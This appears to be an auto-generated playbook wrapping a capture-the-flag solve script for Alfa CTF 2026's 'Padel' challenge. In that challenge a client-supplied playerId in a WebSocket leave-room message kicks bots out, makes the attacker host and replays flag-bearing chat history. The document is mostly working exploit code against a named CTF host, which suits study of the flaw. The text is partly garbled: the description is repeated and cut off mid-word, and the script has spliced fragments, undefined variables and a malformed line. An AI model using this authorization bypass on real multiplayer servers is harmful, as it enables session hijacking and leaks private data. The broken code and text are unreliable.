# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A3B455ECA562D73`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: padel/solve/exploit.py
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/padel/solve/exploit.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Padel exploit - Alfa CTF 2026.

Vuln: server/GameServer.js:657
    const { playerId: leavingId } = { playerId, ...msg };
Client-controlled msg.playerId overrides authenticated playerId in C_LEAVE_ROOM.

Win condition (server/Room.js:209-222):
    On host removal, hostId reassigned to players.keys().next().value.
    If isOfficial && newHost is real (not bot) && has ws:
        room._replayChatHistoryTo(newHost.ws)
    Chat history was seeded with the flag (Room.js:13-18).

Plan:
1. /register -> get sid cookie.
2. Connect WS /ws (no room) -> receive S_OFFICIAL_LIST -> pick first official id.
3. Connect WS /ws?room= -> server materializes room with 3 bots, then addPlayer(me).
   players Map order: bot1, bot2, bot3, me.  hostId=bot1 (set on first addBot).
4. Send c_leave_room {playerId: bot1_id}; host -> bot2 (next in Map). repeat.
5. After kicking 3rd bot, hostId -> me. _replayChatHistoryT

## Concept

Padel exploit - Alfa CTF 2026.

Vuln: server/GameServer.js:657
    const { playerId: leavingId } = { playerId, ...msg };
Client-controlled msg.playerId overrides authenticated playerId in C_LEAVE_ROOM.

Win condition (server/Room.js:209-222):
    On host removal, hostId reassigned to players.keys().next().value.
    If isOfficial && newHost is real (not bot) && has ws:
        room._replayChatHistoryTo(newHost.ws)
    Chat history was seeded with the flag (Room.js:13-18).

Plan:
1. /register -> get sid cookie.
2. Connect WS /ws (no room) -> receive S_OFFICIAL_LIST -> pick first official id.
3. Connect WS /ws?room= -> server materializes room with 3 bots, then addPlayer(me).
   players Map order: bot1, bot2, bot3, me.  hostId=bot1 (set on first addBot).
4. Send c_leave_room {playerId: bot1_id}; host -> bot2 (next in Map). repeat.
5. After kicking 3rd bot, hostId -> me. _replayChatHistoryT

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- miscellaneous
- Python

## Tools

python

## Phases

### analysis: Review the documented script

Padel exploit - Alfa CTF 2026.

Vuln: server/GameServer.js:657
    const { playerId: leavingId } = { playerId, ...msg };
Client-controlled msg.playerId overrides authenticated playerId in C_LEAVE_ROOM.

Win condition (server/Room.js:209-222):
    On host removal, hostId reassigned to players.keys().next().value.
    If isOfficial && newHost is real (not bot) && has ws:
        room._replayChatHistoryTo(newHost.ws)
    Chat history was seeded with the flag (Room.js:13-18).

Plan:
1. /register -> get sid cookie.
2. Connect WS /ws (no room) -> receive S_OFFICIAL_LIST -> pick first official id.
3. Connect WS /ws?room= -> server materializes room with 3 bots, then addPlayer(me).
   players Map order: bot1, bot2, bot3, me.  hostId=bot1 (set on first addBot).
4. Send c_leave_room {playerId: bot1_id}; host -> bot2 (next in Map). repeat.
5. After kicking 3rd bot, hostId -> me. _replayChatHistoryT

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
Padel exploit - Alfa CTF 2026.

Vuln: server/GameServer.js:657
    const { playerId: leavingId } = { playerId, ...msg };
Client-controlled msg.playerId overrides authenticated playerId in C_LEAVE_ROOM.

Win condition (server/Room.js:209-222):
    On host removal, hostId reassigned to players.keys().next().value.
    If isOfficial && newHost is real (not bot) && has ws:
        room._replayChatHistoryTo(newHost.ws)
    Chat history was seeded with the flag (Room.js:13-18).

Plan:
1. /register -> get sid cookie.
2. Connect WS /ws (no room) -> receive S_OFFICIAL_LIST -> pick first official id.
3. Connect WS /ws?room= -> server materializes room with 3 bots, then addPlayer(me).
   players Map order: bot1, bot2, bot3, me.  hostId=bot1 (set on first addBot).
4. Send c_leave_room {playerId: bot1_id}; host -> bot2 (next in Map). repeat.
5. After kicking 3rd bot, hostId -> me. _replayChatHistoryTo fires synchronously.
6. We receive 4 S_CHAT messages (the OFFICIAL_CHAT_PRELUDE). 3rd one contains the flag.

We grep "alfa{...}" from incoming s_chat messages and exit.
"""
import asyncio
import json
import re
import sys
import time
import urllib.parse
import urllib.request
import http.client
import ssl
import secrets
from urllib.parse import urlparse

import websockets

TARGET_HTTP = "https://padel-ouvfodi3.alfactf.ru"
TARGET_WS = "wss://padel-ouvfodi3.alfactf.ru"
DUMP_PATH = "/Users/cyanogen/Documents/ctf/alfa-ctf-2026/tasks-2026/padel/solve/dump.txt"
FLAG_PATH = "/Users/cyanogen/Documents/ctf/alfa-ctf-2026/tasks-2026/padel/solve/flag.txt"

FLAG_RE = re.compile(r"alfa\{[^}]+\}")

def http_post_form(url, fields):
    """POST application/x-www-form-urlencoded; return (status, headers_dict, body, set_cookie)."""
    parsed = urlparse(url)
    body = urllib.parse.urlencode(fields).encode()
    if parsed.scheme == "https":
        conn = http.client.HTTPSConnection(parsed.hostname, parsed.port or 443, timeout=15)
    else:
        conn = http.client.HTTPConnection(parsed.hostname, parsed.port or 80, timeout=15)
    conn.request(
        "POST",
        parsed.path,
        body=body,
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "Content-Length": str(len(body)),
        },
    )
    resp = conn.getresponse()
    raw = resp.read()
    set_cookie = resp.getheader("Set-Cookie") or ""
    return resp.status, dict(resp.getheaders()), raw.decode("utf-8", "replace"), set_cookie

def parse_sid(set_cookie):
    # padel_sid=; Path=...
    if not set_cookie:
        return None
    for chunk in set_cookie.split(","):
        for part in chunk.split(";"):
            part = part.strip()
            if part.startswith("padel_sid="):
                return part.split("=", 1)[1]
    return None

def register():
    suffix = secrets.token_hex(5)
    username = f"<REDACTED_FLAG>"  # 13 chars
    password = <REDACTED_SECRET>"  # >= 9
    status, headers, body, sc = http_post_form(
        f"{TARGET_HTTP}/register",
        {"username": username, "password": password},
    )
    print(f"[+] /register -> {status} body={body[:200]}", flush=True)
    sid = parse_sid(sc)
    if not sid:
        # try login if conflict
        status, headers, body, sc = http_post_form(
            f"{TARGET_HTTP}/login",
            {"username": username, "password": password},
        )
        sid = parse_sid(sc)
    if not sid:
        raise RuntimeError(f"no sid; set-cookie={sc!r}")
    print(f"[+] sid={sid}", flush=True)
    return username, sid

async def recv_until(ws, predicate, timeout=10.0, log=None):
    end = time.time() + timeout
    while time.time()  get S_OFFICIAL_LIST
    print("[+] WS connecting (no room) to fetch official list", flush=True)
    async with websockets.connect(f"{TARGET_WS}/ws", additional_headers=headers, max_size=2**20) as ws:
        # collect a bit
        bag = []
        await collect_for(ws, 3.0, bag)
        for m in bag:
            log_msg(">", req)
            await ws.send(json.dumps(req))
            res = await recv_until(ws, lambda m: m.get("type") == "s_official_list", timeout=5.0)
            if res:
                log_msg(">", cmd)
            await ws.send(json.dumps(cmd))
            # short wait between kicks to let server process
            await asyncio.sleep(0.15)

        # Step D: collect chat replay messages (and any others) for ~3s
        bag2 = []
        await collect_for(ws, 4.0, bag2)
        for m in bag2:
            log_msg("<<", m)
            if m.get("type") == "s_chat":
                t = m.get("text", "")
                hit = FLAG_RE.search(t)
                if hit:
                    flag_seen = hit.group(0)

        if flag_seen:
            print(f"[+] FLAG: {flag_seen}", flush=True)
            with open(FLAG_PATH, "w") as f:
                f.write(flag_seen + "\n")
            dump.close()
            return flag_seen
        else:
            # plan B: reconnect — onConnection branch will replay because hostId == playerId
            print("[!] no flag in immediate replay; reconnecting to trigger onConnection replay branch", flush=True)

    async with websockets.connect(
        f"{TARGET_WS}/ws?room={urllib.parse.quote(room_id)}",
        additional_headers=headers,
        max_size=2**20,
    ) as ws:
        bag3 = []
        await collect_for(ws, 5.0, bag3)
        flag_seen = None
        for m in bag3:
            log_msg("<<", m)
            if m.get("type") == "s_chat":
                t = m.get("text", "")
                hit = FLAG_RE.search(t)
                if hit:
                    flag_seen = hit.group(0)
        if flag_seen:
            print(f"[+] FLAG (after reconnect): {flag_seen}", flush=True)
            with open(FLAG_PATH, "w") as f:
                f.write(flag_seen + "\n")
            dump.close()
            return flag_seen

    dump.close()
    raise RuntimeError("flag not found")

def main():
    flag = asyncio.run(run())
    print(flag)

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `padel/solve/exploit.py`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/padel/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
